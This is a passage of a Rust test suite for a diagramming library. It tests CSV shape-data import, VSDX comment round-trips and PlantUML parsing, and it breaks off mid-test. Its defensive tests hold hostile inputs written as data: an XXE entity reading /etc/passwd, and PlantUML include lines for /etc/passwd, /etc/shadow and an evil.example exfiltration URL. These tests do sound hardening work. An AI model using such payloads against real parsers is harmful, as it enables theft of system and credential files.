                        ("Down".into(), Color::rgb(0xDC, 0x26, 0x26)),
                        ("Healthy".into(), Color::rgb(0x16, 0xA3, 0x4A)),
                    ],
                },
                DataGraphicRule::DataBar { prop: "Load".into(), min: 0.0, max: 100.0, color: Color::rgb(0x25, 0x63, 0xEB) },
                DataGraphicRule::IconSet { prop: "Load".into(), thresholds: vec![30.0, 70.0] },
                DataGraphicRule::TextCallout { prop: "Tier".into(), label: "Tier".into() },
            ],
        });
        doc.pages[0].add_shape(s10);

        // Shape 11: matched by ShapeName (blank ShapeID in CSV).
        let mut s11 = Shape::new_rect(11, 5.0, 1.0, 2.0, 1.0);
        s11.name = "AuthNode".into();
        s11.text = ShapeText::plain("Auth");
        doc.pages[0].add_shape(s11);

        // Shape 12: matched by Label (blank ShapeID and ShapeName in CSV).
        let mut s12 = Shape::new_rect(12, 8.0, 1.0, 2.0, 1.0);
        s12.name = "Shape.12".into();
        s12.text = ShapeText::plain("Billing DB");
        doc.pages[0].add_shape(s12);

        // UTF-8 BOM + quoted RFC 4180 fields + unmatched row.
        let csv = "\u{FEFF}Page,ShapeID,ShapeName,Label,Status,Load,Tier\r\n\
                   Prod,10,,,Healthy,92,\"Gold, \"\"Primary\"\"\"\r\n\
                   Prod,,AuthNode,,Degraded,55,\r\n\
                   Prod,,,Billing DB,Healthy,18,Silver\r\n\
                   Prod,999,,,Ghost,0,None\r\n";
        let st = shape_data::import_shape_data_csv(&mut doc, csv.as_bytes())?;
        if st.rows_read != 4 || st.shapes_matched != 3 || st.unmatched_rows != 1 || st.pages_recalculated != 1 {
            return Err(format!("unexpected import stats: {st:?}"));
        }

        let u10 = doc.pages[0].shape(10).ok_or("missing shape 10")?;
        if u10.text.plain_string() != "GW [Healthy / 92%]" {
            return Err(format!("live <fld> did not refresh: {:?}", u10.text.plain_string()));
        }
        if u10.cells.get("User.DoubleLoad").and_then(|c| c.val.as_f64()) != Some(184.0) {
            return Err(format!("dependent ShapeSheet formula did not recalc: {:?}", u10.cells.get("User.DoubleLoad")));
        }
        let tier10 = u10.properties.iter().find(|p| p.name == "Tier").map(|p| p.value.as_str());
        if tier10 != Some("Gold, \"Primary\"") {
            return Err(format!("quoted CSV property mismatch: {tier10:?}"));
        }
        let dg = lower_data_graphic(&doc, u10, &IDENTITY, &StubFonts);
        let want_green = Color::rgb(0x16, 0xA3, 0x4A);
        if dg.fill_override != Some(want_green) {
            return Err(format!("ColorByValue did not refresh to Healthy green: {:?}", dg.fill_override));
        }
        if dg.overlays.is_empty() {
            return Err("DataBar/IconSet/TextCallout overlays missing after bulk CSV refresh".into());
        }
        // Verify sparse CSV did NOT insert an empty `Tier` property on Shape 11.
        let u11 = doc.pages[0].shape(11).ok_or("missing shape 11")?;
        if u11.properties.iter().any(|p| p.name == "Tier") {
            return Err("sparse empty CSV cell polluted Shape 11 with empty Tier property".into());
        }
        let u12 = doc.pages[0].shape(12).ok_or("missing shape 12")?;
        if u12.properties.iter().find(|p| p.name == "Tier").map(|p| p.value.as_str()) != Some("Silver") {
            return Err("Label-matched Shape 12 did not receive Tier=Silver".into());
        }
        // Render page to confirm zero panics after refresh.
        let _ = draw_page(&doc, 0, &StubFonts, &DrawOptions::default());
        Ok(())
    });

    // 88. Adversarial CSV bombs: > 8 MiB, invalid UTF-8, unclosed quotes, stray quote chars,
    //     > 50,000 rows, > 256 cols, huge cell (> MAX_FORMULA_BYTES), huge header (> MAX_NAME_BYTES),
    //     and missing key columns all fail closed without panic.
    r.run("shape-data-adversarial-csv-bombs", || {
        let mut doc = Diagram::new();
        doc.pages[0].add_shape(Shape::new_rect(1, 0.0, 0.0, 1.0, 1.0));

        // 1. > MAX_CSV_BYTES (8 MiB + 1)
        let big = vec![b'a'; MAX_CSV_BYTES + 1];
        if shape_data::import_shape_data_csv(&mut doc, &big).is_ok() {
            return Err("> 8 MiB CSV was accepted".into());
        }
        // 2. Invalid UTF-8
        if shape_data::import_shape_data_csv(&mut doc, b"ShapeID,Status\n1,\xFF\xFE\n").is_ok() {
            return Err("invalid UTF-8 CSV was accepted".into());
        }
        // 3. Unclosed quoted field
        if shape_data::import_shape_data_csv(&mut doc, b"ShapeID,Status\n1,\"unterminated").is_ok() {
            return Err("unclosed quote CSV was accepted".into());
        }
        // 4. Garbage after closing quote
        if shape_data::import_shape_data_csv(&mut doc, b"ShapeID,Status\n1,\"ok\"trailing\n").is_ok() {
            return Err("garbage after closing quote CSV was accepted".into());
        }
        // 5. Quote inside unquoted field
        if shape_data::import_shape_data_csv(&mut doc, b"ShapeID,Status\n1,bad\"quote\n").is_ok() {
            return Err("quote in unquoted CSV field was accepted".into());
        }
        // 6. > MAX_CSV_ROWS (50,001 rows)
        let mut rows_bomb = String::from("ShapeID,Status\n");
        for _ in 0..=MAX_CSV_ROWS {
            rows_bomb.push_str("1,ok\n");
        }
        if shape_data::import_shape_data_csv(&mut doc, rows_bomb.as_bytes()).is_ok() {
            return Err("> 50,000 rows CSV was accepted".into());
        }
        // 7. > MAX_CSV_COLS (257 cols)
        let cols_bomb = (0..=MAX_CSV_COLS).map(|i| format!("C{i}")).collect::<Vec<_>>().join(",");
        if shape_data::import_shape_data_csv(&mut doc, cols_bomb.as_bytes()).is_ok() {
            return Err("> 256 columns CSV was accepted".into());
        }
        // 8. Huge cell (> MAX_FORMULA_BYTES)
        let mut cell_bomb = String::from("ShapeID,Status\n1,");
        cell_bomb.push_str(&"X".repeat(MAX_FORMULA_BYTES + 1));
        if shape_data::import_shape_data_csv(&mut doc, cell_bomb.as_bytes()).is_ok() {
            return Err("huge cell (> MAX_FORMULA_BYTES) CSV was accepted".into());
        }
        // 9. Huge header (> MAX_NAME_BYTES)
        let mut hdr_bomb = String::from("ShapeID,");
        hdr_bomb.push_str(&"H".repeat(MAX_NAME_BYTES + 1));
        hdr_bomb.push_str("\n1,ok\n");
        if shape_data::import_shape_data_csv(&mut doc, hdr_bomb.as_bytes()).is_ok() {
            return Err("huge header (> MAX_NAME_BYTES) CSV was accepted".into());
        }
        // 10. Empty / missing key columns
        if shape_data::import_shape_data_csv(&mut doc, b"").is_ok()
            || shape_data::import_shape_data_csv(&mut doc, b"Status,Owner\nOK,Alice\n").is_ok()
        {
            return Err("empty or keyless CSV was accepted".into());
        }
        Ok(())
    });

    // 89. Lossless `[MS-VSDX]` `visio/comments.xml` round-trip (`Diagram` -> `.vsdx` -> `Diagram` -> `.odiagram` -> `.vsdx`):
    //     verifies `<Authors>`, `<AuthorEntry>`, `<CommentList>`, `<CommentEntry>`, `visio/_rels/document.xml.rels`,
    //     `[Content_Types].xml`, XML escaping, page-level & shape-anchored comments, resolved flag, and no opaque duplication.
    r.run("vsdx-lossless-comments-xml-roundtrip", || {
        let mut doc = Diagram::new();
        doc.pages[0].name = "Architecture".into();
        doc.pages[0].add_shape(Shape::new_rect(10, 1.0, 2.0, 2.5, 1.0));
        let mut p2 = Page::new(2, "Deployment");
        p2.add_shape(Shape::new_rect(20, 3.0, 3.0, 2.0, 1.0));
        doc.pages.push(p2);

        doc.comment_authors = vec![
            CommentAuthor { id: 1, name: "Alice & Bob <Review>".into(), initials: "A&B".into() },
            CommentAuthor { id: 2, name: "Charlie \"Ops\"".into(), initials: "CO".into() },
        ];
        doc.comments = vec![
            CommentEntry {
                id: 101,
                page_id: 1,
                shape_id: Some(10),
                author_id: 1,
                x_in: 2.25,
                y_in: 3.75,
                date_iso: "2026-12-02T14:30:00Z".into(),
                text: "Verify TLS <1.3> & \"HSTS\"\nLine 2".into(),
                resolved: false,
            },
            CommentEntry {
                id: 102,
                page_id: 1,
                shape_id: None,
                author_id: 2,
                x_in: 6.5,
                y_in: 7.125,
                date_iso: "2026-12-02T15:00:00Z".into(),
                text: "Page-level signoff complete".into(),
                resolved: true,
            },
            CommentEntry {
                id: 103,
                page_id: 2,
                shape_id: Some(20),
                author_id: 2,
                x_in: 4.0,
                y_in: 3.5,
                date_iso: "2026-12-02T16:15:00Z".into(),
                text: "Pin replica count".into(),
                resolved: false,
            },
        ];

        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;

        // Inspect emitted OPC parts directly.
        let z = Archive::open(&vsdx_bytes).map_err(|e| format!("open zip: {e}"))?;
        let c_entry = z.find("visio/comments.xml").ok_or("missing visio/comments.xml in ZIP")?;
        let c_raw = z.read(c_entry).map_err(|e| e.to_string())?;
        let c_xml = std::str::from_utf8(&c_raw).map_err(|_| "comments.xml not UTF-8")?;
        if !c_xml.contains("<Authors>") || !c_xml.contains("<AuthorEntry") || !c_xml.contains("<CommentEntry") {
            return Err("comments.xml missing expected <Authors>/<AuthorEntry>/<CommentEntry> elements".into());
        }
        let rels_entry = z.find("visio/_rels/document.xml.rels").ok_or("missing document.xml.rels")?;
        let rels_raw = z.read(rels_entry).map_err(|e| e.to_string())?;
        let rels_xml = std::str::from_utf8(&rels_raw).map_err(|_| "document.xml.rels not UTF-8")?;
        if !rels_xml.contains(vsdx::REL_COMMENTS) || !rels_xml.contains("comments.xml") {
            return Err("document.xml.rels missing REL_COMMENTS relationship".into());
        }
        let ct_entry = z.find("[Content_Types].xml").ok_or("missing [Content_Types].xml")?;
        let ct_raw = z.read(ct_entry).map_err(|e| e.to_string())?;
        let ct_xml = std::str::from_utf8(&ct_raw).map_err(|_| "[Content_Types].xml not UTF-8")?;
        if !ct_xml.contains(vsdx::CT_COMMENTS) {
            return Err("[Content_Types].xml missing CT_COMMENTS override".into());
        }

        // First round-trip: VSDX -> Diagram.
        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        if rt.opaque_parts.iter().any(|p| p.path.eq_ignore_ascii_case("visio/comments.xml")) {
            return Err("visio/comments.xml was duplicated into opaque_parts".into());
        }
        if rt.comment_authors != doc.comment_authors {
            return Err(format!("comment_authors mismatch:\n  got:  {:?}\n  want: {:?}", rt.comment_authors, doc.comment_authors));
        }
        if rt.comments != doc.comments {
            return Err(format!("comments mismatch:\n  got:  {:?}\n  want: {:?}", rt.comments, doc.comments));
        }
        if rt.next_id <= 103 {
            return Err(format!("next_id {} did not advance past max comment id 103", rt.next_id));
        }

        // Double round-trip through native `.odiagram` -> `.vsdx` -> `read`.
        let native = write_diagram(&rt, None).map_err(|e| format!("write_diagram: {e}"))?;
        let rt_native = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        let vsdx2 = vsdx::write(&rt_native, Vec::new()).map_err(|e| format!("vsdx::write 2: {e}"))?;
        let (rt2, _) = vsdx::read(&vsdx2).map_err(|e| format!("vsdx::read 2: {e}"))?;
        if rt2.comment_authors != doc.comment_authors || rt2.comments != doc.comments {
            return Err("comments lost fidelity across .vsdx -> .odiagram -> .vsdx double round-trip".into());
        }
        Ok(())
    });

    // 90. Adversarial `visio/comments.xml`: DTD/XXE refused, oversized > MAX_COMMENTS_BYTES refused,
    //     NaN/Inf/garbage pin coords refused, oversized comment text (> MAX_COMMENT_BYTES) refused,
    //     > MAX_COMMENTS_PER_PAGE refused, and > MAX_COMMENT_AUTHORS refused.
    r.run("vsdx-adversarial-comments-xml-dtd-oversized-nan-limits", || {
        let wrap_comments = |comments_xml: &[u8]| -> Vec<u8> {
            let doc_xml = br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
            let pages_xml = br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#;
            let page_xml = br#"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
            minimal_pkg(&[
                (
                    "[Content_Types].xml",
                    br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/><Override PartName="/visio/comments.xml" ContentType="application/vnd.ms-visio.comments+xml"/></Types>"#,
                ),
                (
                    "_rels/.rels",
                    br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#,
                ),
                ("visio/document.xml", doc_xml),
                (
                    "visio/_rels/document.xml.rels",
                    br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/comments" Target="comments.xml"/></Relationships>"#,
                ),
                ("visio/pages/pages.xml", pages_xml),
                (
                    "visio/pages/_rels/pages.xml.rels",
                    br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#,
                ),
                ("visio/pages/page1.xml", page_xml),
                ("visio/comments.xml", comments_xml),
            ])
        };

        // 1. DTD / XXE bomb in comments.xml
        let dtd = br#"<?xml version="1.0"?><!DOCTYPE Comments [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"><CommentList><CommentEntry AuthorID="1" PageID="1" X="1" Y="1">&xxe;</CommentEntry></CommentList></Comments>"#;
        if vsdx::read(&wrap_comments(dtd)).is_ok() {
            return Err("DTD in visio/comments.xml was accepted".into());
        }

        // 2. Oversized visio/comments.xml (> MAX_COMMENTS_BYTES = 8 MiB) via central-directory size
        let tiny_valid = br#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#;
        let oversized = patch_zip_uncompressed_size(
            wrap_comments(tiny_valid),
            "visio/comments.xml",
            (vsdx::read::MAX_COMMENTS_BYTES as u32) + 1024,
        );
        if vsdx::read(&oversized).is_ok() {
            return Err("oversized visio/comments.xml (> 8 MiB) was accepted".into());
        }

        // 3. NaN, Inf, -Inf, and garbage pin coordinates
        for bad_xy in [
            r#"X="NaN" Y="1""#,
            r#"X="1" Y="inf""#,
            r#"X="-Infinity" Y="1""#,
            r#"X="1e500" Y="1""#,
            r#"X="notanumber" Y="1""#,
        ] {
            let xml = format!(
                r#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Authors><AuthorEntry ID="1" Name="A" Initials="A"/></Authors><CommentList><CommentEntry AuthorID="1" PageID="1" {bad_xy}>hi</CommentEntry></CommentList></Comments>"#
            );
            if vsdx::read(&wrap_comments(xml.as_bytes())).is_ok() {
                return Err(format!("bad comment coordinates ({bad_xy}) were accepted"));
            }
        }

        // 4. Oversized comment text (> MAX_COMMENT_BYTES)
        let big_text = "A".repeat(MAX_COMMENT_BYTES + 1);
        let big_xml = format!(
            r#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Authors><AuthorEntry ID="1" Name="A" Initials="A"/></Authors><CommentList><CommentEntry AuthorID="1" PageID="1" X="1" Y="1">{big_text}</CommentEntry></CommentList></Comments>"#
        );
        if vsdx::read(&wrap_comments(big_xml.as_bytes())).is_ok() {
            return Err("comment text > MAX_COMMENT_BYTES was accepted".into());
        }

        // 5. > MAX_COMMENTS_PER_PAGE entries on one page
        let mut many_xml = String::from(
            r#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Authors><AuthorEntry ID="1" Name="A" Initials="A"/></Authors><CommentList>"#,
        );
        for i in 0..=MAX_COMMENTS_PER_PAGE {
            many_xml.push_str(&format!(
                r#"<CommentEntry ID="{}" AuthorID="1" PageID="1" X="1" Y="1">c{i}</CommentEntry>"#,
                i + 1
            ));
        }
        many_xml.push_str("</CommentList></Comments>");
        if vsdx::read(&wrap_comments(many_xml.as_bytes())).is_ok() {
            return Err("> MAX_COMMENTS_PER_PAGE comments were accepted".into());
        }

        // 6. > MAX_COMMENT_AUTHORS authors
        let mut auth_xml = String::from(
            r#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Authors>"#,
        );
        for i in 0..=MAX_COMMENT_AUTHORS {
            auth_xml.push_str(&format!(r#"<AuthorEntry ID="{}" Name="U{i}" Initials="U"/>"#, i + 1));
        }
        auth_xml.push_str("</Authors></Comments>");
        if vsdx::read(&wrap_comments(auth_xml.as_bytes())).is_ok() {
            return Err("> MAX_COMMENT_AUTHORS authors were accepted".into());
        }
        Ok(())
    });

    // 91. Resilient `visio/comments.xml` edge cases: unknown AuthorID produces structured
    //     `Kind::Approximate` fidelity note without panic, flat `<CommentEntry>` under `<Comments>`
    //     (Visio 2011 namespace), `PinX`/`PinY` + `EditDate` fallbacks, `ShapeID="0"` -> `None`,
    //     and missing/duplicate `ID` auto-allocation survive `.odiagram` + `draw_page`.
    r.run("vsdx-adversarial-comments-unknown-author-and-flat-entries", || {
        let doc_xml = br#"<?xml version="1.0"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2011/1/core"/>"#;
        let pages_xml = br#"<?xml version="1.0"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2011/1/core" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#;
        let page_xml = br#"<?xml version="1.0"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2011/1/core"/>"#;
        let comments_xml = br#"<?xml version="1.0"?><Comments xmlns="http://schemas.microsoft.com/office/visio/2011/1/core">
            <Authors><AuthorEntry ID="1" Name="Known" Initials="KN"/></Authors>
            <CommentEntry AuthorID="99999" PageID="1" ShapeID="0" EditDate="2026-12-01T00:00:00Z" Done="true" PinX="1.5" PinY="2.5">Ghost author note</CommentEntry>
            <CommentEntry ID="1" AuthorID="1" PageID="1" X="3.0" Y="4.0">Known author note</CommentEntry>
        </Comments>"#;
        let pkg = minimal_pkg(&[
            (
                "[Content_Types].xml",
                br#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/><Override PartName="/visio/comments.xml" ContentType="application/vnd.ms-visio.comments+xml"/></Types>"#,
            ),
            (
                "_rels/.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#,
            ),
            ("visio/document.xml", doc_xml),
            (
                "visio/_rels/document.xml.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/visio/2010/relationships/comments" Target="comments.xml"/></Relationships>"#,
            ),
            ("visio/pages/pages.xml", pages_xml),
            (
                "visio/pages/_rels/pages.xml.rels",
                br#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#,
            ),
            ("visio/pages/page1.xml", page_xml),
            ("visio/comments.xml", comments_xml),
        ]);

        let (doc, loaded) = vsdx::read(&pkg).map_err(|e| format!("vsdx::read: {e}"))?;
        if doc.comments.len() != 2 {
            return Err(format!("expected 2 comments, got {}", doc.comments.len()));
        }
        let c0 = &doc.comments[0];
        if c0.author_id != 99999 || c0.shape_id.is_some() || !c0.resolved || c0.date_iso != "2026-12-01T00:00:00Z" || (c0.x_in - 1.5).abs() > 1e-9 || (c0.y_in - 2.5).abs() > 1e-9 {
            return Err(format!("unexpected first comment: {c0:?}"));
        }
        if c0.id == doc.comments[1].id {
            return Err("duplicate comment IDs were not disambiguated".into());
        }
        if !loaded.report.lines().iter().any(|l| l.starts_with("approximate\t") && l.contains("unknown author")) {
            return Err(format!("missing Kind::Approximate note for unknown author ID: {:?}", loaded.report.lines()));
        }
        let native = write_diagram(&doc, None).map_err(|e| format!("write_diagram: {e}"))?;
        let rt = read_diagram(&native).map_err(|e| format!("read_diagram: {e}"))?;
        let _ = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
        Ok(())
    });

    // 92. Verifier-w7 regressions: multi-byte UTF-8 CSV headers (`ééé`, `日本語`, `Prop.Status`),
    //     blank-line flood bounded by MAX_CSV_ROWS, and mixed-case opaque `visio/Comments.xml`
    //     alongside structured comments never emits a dangling duplicate `REL_COMMENTS`.
    r.run("verifier-w7-regressions-utf8-csv-and-mixed-case-comments", || {
        let mut doc = Diagram::new();
        doc.pages[0].add_shape(Shape::new_rect(1, 0.0, 0.0, 2.0, 1.0));

        // 1. Multi-byte UTF-8 headers where byte index 5 falls mid-codepoint.
        let utf8_csv = "ShapeID,ééé,日本語,Prop.Status\r\n1,café,テスト,Healthy\r\n";
        let st = shape_data::import_shape_data_csv(&mut doc, utf8_csv.as_bytes())?;
        if st.shapes_matched != 1 || st.properties_inserted != 3 {
            return Err(format!("UTF-8 header import stats mismatch: {st:?}"));
        }
        let s1 = doc.pages[0].shape(1).ok_or("missing shape 1")?;
        if s1.properties.iter().find(|p| p.name == "ééé").map(|p| p.value.as_str()) != Some("café")
            || s1.properties.iter().find(|p| p.name == "日本語").map(|p| p.value.as_str()) != Some("テスト")
            || s1.properties.iter().find(|p| p.name == "Status").map(|p| p.value.as_str()) != Some("Healthy")
        {
            return Err(format!("UTF-8 CSV properties mismatch: {:?}", s1.properties));
        }

        // 2. Blank-line flood (> MAX_CSV_ROWS empty newlines) rejected cleanly.
        let mut blank_flood = String::from("ShapeID,Status\n");
        blank_flood.push_str(&"\n".repeat(MAX_CSV_ROWS + 5));
        if shape_data::import_shape_data_csv(&mut doc, blank_flood.as_bytes()).is_ok() {
            return Err("blank-line flood > MAX_CSV_ROWS was accepted".into());
        }

        // 3. Mixed-case opaque `visio/Comments.xml` + structured `doc.comments` emits exactly ONE REL_COMMENTS.
        doc.comment_authors.push(CommentAuthor { id: 1, name: "Alice".into(), initials: "AL".into() });
        doc.comments.push(CommentEntry {
            id: 1,
            page_id: 1,
            shape_id: Some(1),
            author_id: 1,
            x_in: 1.0,
            y_in: 0.5,
            date_iso: "2026-12-02T12:00:00Z".into(),
            text: "Structured comment wins".into(),
            resolved: false,
        });
        doc.opaque_parts.push(OpaquePart {
            path: "visio/Comments.xml".into(),
            content_type: vsdx::CT_COMMENTS.into(),
            data: b"<Comments/>".to_vec(),
        });
        let vsdx_bytes = vsdx::write(&doc, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let z = Archive::open(&vsdx_bytes).map_err(|e| format!("open zip: {e}"))?;
        let rels_entry = z.find("visio/_rels/document.xml.rels").ok_or("missing document.xml.rels")?;
        let rels_raw = z.read(rels_entry).map_err(|e| e.to_string())?;
        let rels_xml = std::str::from_utf8(&rels_raw).map_err(|_| "rels not UTF-8")?;
        let rel_count = rels_xml.matches(vsdx::REL_COMMENTS).count();
        if rel_count != 1 || rels_xml.contains("Comments.xml") {
            return Err(format!("mixed-case opaque Comments.xml leaked dangling/duplicate REL_COMMENTS ({rel_count}): {rels_xml}"));
        }
        let (rt, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        if rt.comments.len() != 1 || rt.comments[0].text != "Structured comment wins" {
            return Err(format!("structured comment lost on round-trip: {:?}", rt.comments));
        }
        Ok(())
    });

    // 93. PlantUML component/architecture with packages + `left to right direction` + labeled solid/dashed arrows
    r.run("plantuml-component-architecture-packages-lr-arrows", || {
        let puml = r#"
@startuml Edge Architecture
left to right direction

package "Ingress Layer" as ingress {
  cloud "CDN" as cdn
  rectangle "API Gateway" as gw #DBEAFE
}

package "Core Services" as core {
  component "Auth Service" as auth
  [Billing Engine] as billing
  database "Primary DB" as db
  queue "Event Bus" as bus
}

cdn --> gw : HTTPS
gw --> auth : verify JWT
gw --> billing : gRPC
billing ..> db : SQL write
billing ->> bus : emit invoice
note right of gw : TLS 1.3 terminated
@enduml
"#;
        let (doc, loaded) = plantuml::read(puml.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "plantuml-arch")?;
        if doc.title != "Edge Architecture" {
            return Err(format!("unexpected PlantUML title: {:?}", doc.title));
        }
        if loaded.nodes < 7 || loaded.edges < 6 {
            return Err(format!(
                "expected >=7 nodes (6 + note) and >=6 edges (5 + note link), got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let containers: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        if containers.len() != 2 || containers.iter().any(|c| c.structure.members.is_empty()) {
            return Err(format!("expected 2 populated package containers, got {}", containers.len()));
        }
        assert_contains_labels(
            &doc,
            &[
                "Ingress Layer",
                "Core Services",
                "API Gateway",
                "Auth Service",
                "Billing Engine",
                "Primary DB",
                "Event Bus",
                "HTTPS",
                "SQL write",
                "TLS 1.3 terminated",
            ],
            "plantuml-arch",
        )?;
        let has_dashed = page.shapes.iter().any(|s| {
            s.is_1d
                && s.style
                    .stroke
                    .as_ref()
                    .is_some_and(|st| st.dash == DashPattern::Dash)
        });
        if !has_dashed {
            return Err("missing dashed connector for ..> arrow".into());
        }
        // Verify LR Sugiyama layout places CDN left of Primary DB.
        let cdn_x = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "CDN")
            .map(|s| s.xform.pin_x)
            .ok_or("missing CDN shape")?;
        let db_x = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "Primary DB")
            .map(|s| s.xform.pin_x)
            .ok_or("missing Primary DB shape")?;
        if !(cdn_x < db_x) {
            return Err(format!("LR layout did not place CDN ({cdn_x}) left of Primary DB ({db_x})"));
        }
        let items = draw_page(&doc, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items for PlantUML architecture".into());
        }
        Ok(())
    });

    // 94. PlantUML sequence/actor/database/usecase diagram (including class block & multi-line note)
    r.run("plantuml-sequence-actor-database-usecase-diagram", || {
        let puml = r#"
@startuml Checkout Flow
actor "Customer" as cust
participant "Web UI" as ui
participant "Order Service" as svc
database "Orders DB" as db
entity "Receipt" as rcpt
(Complete Checkout) as uc_checkout
class Invoice {
  +invoice_id: u64
  +amount_cents: i64
}

cust -> ui : click Buy
ui ->> svc : POST /checkout
svc --> db : INSERT order
db <-- svc : row id
svc ..> rcpt : generate
cust --> uc_checkout : performs
svc -- Invoice
note bottom of db
  Replicated synchronously
  across 3 zones
end note
@enduml
"#;
        let (doc, loaded) = plantuml::read(puml.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "plantuml-seq")?;
        if loaded.nodes != 8 || loaded.edges != 8 {
            return Err(format!(
                "expected 8 nodes (7 + note) and 8 edges (7 + note link), got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        assert_contains_labels(
            &doc,
            &[
                "Customer",
                "Web UI",
                "Order Service",
                "Orders DB",
                "Receipt",
                "Complete Checkout",
                "+invoice_id: u64",
                "POST /checkout",
                "Replicated synchronously",
            ],
            "plantuml-seq",
        )?;
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&native).map_err(|e| e.to_string())?;
        if rt.pages[0].shapes.len() != doc.pages[0].shapes.len() {
            return Err("PlantUML sequence .odiagram round-trip shape count mismatch".into());
        }
        Ok(())
    });

    // 95. PlantUML adversarial `!include /etc/passwd` + `!includeurl https://evil` + `!include<...>` +
    //     `!include"..."` + `!$SECRET=` + `! $x` + `!definelong` + preprocessor macros must emit
    //     `Kind::Inert` notes and leak nothing into diagram shapes or report lines, plus `object { ... }`.
    r.run("plantuml-adversarial-preprocessor-include-neutralized", || {
        let puml = r#"
@startuml
!include /etc/passwd
!include</etc/shadow>
!include"/etc/hosts"
!includeurl https://evil.example/exfil.puml
!include_many /var/db/secrets.iuml
!pragma layout smetana
!define API_SECRET supersecretvalue
!$TOKEN=leak_me_never
! $x = EvilA --> EvilB
!function $steal($x)
  !return $x
!endfunction
!procedure $inject()
  rectangle "InjectedEvilNode"
!endprocedure
!definelong EVIL_LONG(a)
  rectangle "DefinelongEvilNode"
  EvilX --> EvilY
!enddefinelong
object SafeObj {
  field = "ok"
}
[SafeClient] --> [SafeServer] : ping
[SafeServer] --> SafeObj : reads
@enduml
"#;
        let (doc, loaded) = plantuml::read(puml.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "plantuml-inert")?;
        if loaded.nodes != 3 || loaded.edges != 2 {
            return Err(format!(
                "expected 3 safe nodes & 2 edges after stripping macros, got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("inert\t5\t") && l.contains("include")) {
            return Err(format!("expected 5 Kind::Inert include security notes: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("preprocessor")) {
            return Err(format!("missing Kind::Inert preprocessor security note: {lines:?}"));
        }
        // Zero leakage of paths, URLs, secrets, or macro bodies in shapes or report.
        for s in &doc.pages[0].shapes {
            let t = s.text.plain_string();
